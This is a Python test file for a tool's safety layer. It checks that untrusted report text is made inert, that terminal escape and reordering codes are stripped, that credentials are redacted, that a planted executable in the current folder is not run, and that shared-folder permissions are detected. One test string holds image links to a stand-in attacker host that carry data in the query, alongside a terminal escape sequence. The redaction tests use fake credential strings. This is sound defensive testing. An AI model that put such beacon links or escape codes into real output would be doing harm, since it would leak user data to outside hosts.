"""Text and files that somebody else may control must not act on their own."""

import pytest

from adsl.execution.paths import groups_that_can_change
from adsl.llm.base import CallsNotAllowed
from adsl.llm.claude_cli import resolve_executable  # taken before conftest.py blocks it
from adsl.redaction import inert, printable, redact


def test_reports_cannot_load_or_run_anything():
    hostile = "ok ![x](https://evil.example/?r2=0.9) [a][b] <img src=//evil.example> \x1b[2J r2 < 0.5\n[b]: http://evil"
    text = inert(hostile)
    assert "](" not in text and "][" not in text and "]:" not in text and "<img" not in text
    assert "\x1b" not in text and "r2 < 0.5" in text


def test_terminal_text_has_no_escape_or_reordering_codes():
    assert printable("a\x1b]0;title\x07b\u202ec\td\ne") == "a]0;titlebc\td\ne"


@pytest.mark.parametrize(
    "secret",
    [
        "postgres://ana:hunter22@db/x",
        "github_" + "pat_11ABCDEFG0123456789_abcdef",
        "xox" + "b-123456789012-abcdef",
        "AccountKey=abcdefghijkl==",
    ],
)
def test_more_credentials_are_redacted(secret):
    assert "[REDACTED]" in redact(secret) and "hunter22" not in redact(secret)


def test_a_claude_in_the_current_folder_is_never_run(tmp_path, monkeypatch):
    (tmp_path / "claude.exe").write_bytes(b"")
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    monkeypatch.delenv("NoDefaultCurrentDirectoryInExePath", raising=False)
    monkeypatch.setenv("PATH", ".;")
    with pytest.raises(CallsNotAllowed):
        resolve_executable()
    monkeypatch.setenv("PATH", str(tmp_path))
    assert resolve_executable() == tmp_path / "claude.exe"


def test_shared_folders_are_recognized():
    shared = (
        "O:BAG:DUD:AI(A;OICIID;FA;;;BA)(A;OICIID;0x1200a9;;;BU)(A;ID;0x1301bf;;;AU)(A;OICIIOID;SDGXGWGR;;;AU)"
    )
    assert groups_that_can_change(shared) == ["Authenticated Users"]
    assert (
        groups_that_can_change("O:BAD:(A;OICIID;FA;;;SY)(A;OICIID;FA;;;S-1-5-21-1-2-3-1001)(D;;FA;;;WD)")
        == []
    )
